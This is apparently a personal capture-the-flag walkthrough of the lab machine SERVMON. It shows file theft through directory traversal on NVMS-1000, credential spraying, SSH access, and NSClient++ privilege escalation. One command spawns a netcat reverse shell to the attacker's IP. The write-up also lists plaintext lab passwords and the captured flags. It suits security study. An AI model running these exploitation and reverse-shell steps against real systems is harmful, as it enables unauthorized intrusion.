# Enumeration

| Property              | Value                               |
| --------------------- | ----------------------------------- |
| IP                    | 10.10.10.184                        |
| OS family             |                                     |
| Ports                 | 21,22,80,135,139,445,5666,6699,8443 |
| Domain                |                                     |
| Hostname              | SERVMON                             |
| Web server            |                                     |
| Web server language   |                                     |
| Web server frameworks |                                     |

## Foothold
Initial enumeration
- Interesting ports: FTP, HTTP, SMB, HTTPS
- Port 5666: Nagios NRPE -> has CVEs
- Port 6699: P2P protocols
- Port 8443 (HTTPS): NSClient++ -> has exploits
- SMB: no guest access -> can try credentials easily

FTP
- Two notes from users Nadine and Nathan
	- Nathan has Passwords.txt on his desktop
	- There is public access to NVMS, which is the webapp on port 80

HTTP (80)
- Page is called NVMS-1000 -> has directory traversal CVE -> works -> use to get Passwords.txt

Commands
```bash
wget -r ftp://anonymous:anonymous@$ip -P ftpfiles
fb https://$ip:8443 -x html -k  # /api, /metrics
fb http://$ip/Pages -x htm  # Main and Login

# Exploit NVMS CVE

nxc smb $ip -u users.txt -p Passwords.txt  # nadine:L1k3B1gBut7s@W0rk
ssh nadine@$ip  # Retrieved password works!
```
## Privilege escalation

| Property       | Value      |
| -------------- | ---------- |
| Internal ports | 6063, 6699 |
| Processes      |            |
| Architecture   |            |
| Kernel version |            |
| OS name        |            |
| Mounts         |            |
| Hostname       |            |
Logged in as `nadine`
- NSClient++ privilege escalation CVE might work
	- Can't log in due to me trying to access it from an external IP -> we can know this because the request is instantly met with 403 Forbidden and because we are entering the correct password we found on the host
	- In external scripts -> scripts -> Add new: add Key=command and Value=`C:\\Users\\Nadine\\evil.bat` in section /settings/external scripts/scripts/revy
	- In scheduler -> schedules -> Add new: add Key=interval and Value=10s in section /settings/scheduler/schedules/revy_run
		- Then go to "add new" again to add Key=command and Value=revy
	-  (in the top menu) Control -> Reload, then wait for the shell to pop
	- PoC implementation that works really well: https://github.com/xtizi/NSClient-0.5.2.35---Privilege-Escalation

Commands
```bash
nxc smb $ip -u $user -p $pass --shares  # Nothing interesting

# Exploiting NSClient++ 0.5.2.35 public exploit
cat 'c:\program files\nsclient++\nsclient.ini'  # Password = ew2x6SsGTxjRwXOT
ssh -N -L 18443:127.0.0.1:8443 nadine@$ip # On attacker so we can use the password to log into NSClient++ -> works!

# Public PoC for the NSclient++ CVE works really well
nc -lvnp 443
python3 exploit.py "C:\\ProgramData\\nc.exe 10.10.14.16 443 -e cmd.exe" https://127.0.0.1:18443 'ew2x6SsGTxjRwXOT'
type C:\Users\Administrator\Desktop\root.txt
```
# Data
Users

| Username | Password            | Hash | Email | Comments         |
| -------- | ------------------- | ---- | ----- | ---------------- |
| nadine   | `L1k3B1gBut7s@W0rk` |      |       |                  |
| nathan   |                     |      |       |                  |
| admin    | `ew2x6SsGTxjRwXOT`  |      |       | NSClient++ login |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | bf0c0816d2fc6bf184a09e87bf71f298 |
| -------- | -------------------------------- |
| root.txt | fdd0e7adf2c7c8b5c3861486580e89f2 |
# Lessons learned
Accessing services
- Some webapps have a WAF that require you to access it from an internal connection. This is sometimes indicated by an instant 403 response, though OSINT for the specific application might help too

Abusing public exploits
- If the public exploit found on a blog, webpage, or `searchsploit` entry just describes several steps, first look for a public PoC on GitHub. Might be much easier to use.
